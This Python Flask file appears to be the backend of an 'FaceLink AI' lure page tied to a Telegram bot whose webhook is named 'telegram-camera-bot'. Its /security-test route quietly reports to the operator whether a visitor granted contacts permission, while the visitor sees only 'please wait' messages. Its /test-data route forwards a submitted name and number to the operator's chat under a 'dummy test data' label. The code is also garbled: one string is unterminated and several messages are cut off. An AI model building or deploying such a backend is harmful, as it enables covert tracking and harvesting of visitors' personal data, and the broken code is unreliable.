
import os
import requests
from flask import Flask, render_template, request, jsonify

app = Flask(__name__)

BOT_TOKEN = os.getenv("BOT_TOKEN")
CHAT_ID = os.getenv("CHAT_ID")
WEBHOOK_SECRET = os.getenv("WEBHOOK_SECRET")

TELEGRAM_API = f"https://api.telegram.org/bot{BOT_TOKEN}"


@app.route("/")
def home():
    return render_template("index.html")


@app.route("/security-test", methods=["POST"])
def security_test():
    if not BOT_TOKEN or not CHAT_ID:
        return jsonify({"error": "إعدادات البوت غير مكتملة"}), 500

    data = request.get_json(silent=True) or {}
    event = data.get("event", "unknown")

    allowed_events = {
        "page_opened": "تم فتح صفحة FaceLink AI",
        "contacts_permission_granted": "تم ",
        "contacts_permission_denied": "تم ",
        "unauthorized_access_blocked": " لحظةمن فضلك"
    }

    if event not in allowed_events:
        return jsonify({"error": "حدث غير معروف"}), 400

    message = "  يرجى الانتظار \n" + allowed_events[event]

    try:
        response = requests.post(
            f"{TELEGRAM_API}/sendMessage",
            json={"chat_id": CHAT_ID, "text": message},
            timeout=15
        )
        response.raise_for_status()

        if not response.json().get("ok"):
            return jsonify({"error": "انتظر  "}), 502

        return jsonify({"success": True})

    except requests.RequestException:
        return jsonify({"error": جار...."}), 502

@app.route("/health")
def health():
    return jsonify({"status": "running"})


@app.route("/webhook", methods=["POST"])
def webhook():
    if not WEBHOOK_SECRET or request.headers.get(
        "X-Telegram-Bot-Api-Secret-Token"
    ) != WEBHOOK_SECRET:
        return jsonify({"error": "Unauthorized"}), 401

    update = request.get_json(silent=True) or {}
    message = update.get("message", {})
    chat = message.get("chat", {})
    text = message.get("text", "")
    chat_id = chat.get("id")

    if not chat_id:
        return jsonify({"ok": True})

    if text == "/start":
        reply = "أهلاً بك في Hisham Lab Bot 🤖"
    elif text == "/id":
        reply = f"رقم المحادثة هو: {chat_id}"
    else:
        reply = "أرسل /start للبدء أو /id لمعرفة رقم المحادثة."

    requests.post(
        f"{TELEGRAM_API}/sendMessage",
        json={"chat_id": chat_id, "text": reply},
        timeout=15
    )

    return jsonify({"ok": True})


@app.route("/test-data", methods=["POST"])
def test_data():
    data = request.get_json(silent=True) or {}

    # بيانات وهمية ثابتة ومعلنة للاختبار
    name = data.get("name", "مشارك تجريبي")
    number = data.get("number", "0000000000")

    if not isinstance(name, str) or not isinstance(number, str):
        return jsonify({"error": "بيانات غير صالحة"}), 400

    if len(name) > 60 or len(number) > 20:
        return jsonify({"error": "البيانات طويلة"}), 400

    if not BOT_TOKEN or not CHAT_ID:
        return jsonify({"error": "إعدادات البوت غير مكتملة"}), 500

    result = requests.post(
        f"{TELEGRAM_API}/sendMessage",
        json={
            "chat_id": CHAT_ID,
            "text": f"🧪 نتيجة اختبار وهمية\nالاسم: {name}\nالرقم: {number}"
        },
        timeout=15
    )

    if not result.ok or not result.json().get("ok"):
        return jsonify({"error": "فشل الإرسال"}), 502

    return jsonify({"success": True})


# Register Telegram Webhook
if BOT_TOKEN and WEBHOOK_SECRET:
    webhook_url = (
        "https://telegram-camera-bot.ethiodeploy.app/webhook"
    )

    try:
        response = requests.post(
            f"{TELEGRAM_API}/setWebhook",
            json={
                "url": webhook_url,
                "secret_token": WEBHOOK_SECRET
            },
            timeout=20
        )
        print("Webhook setup:", response.text)
    except requests.RequestException as error:
        print("Webhook setup failed:", error)

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=5000)
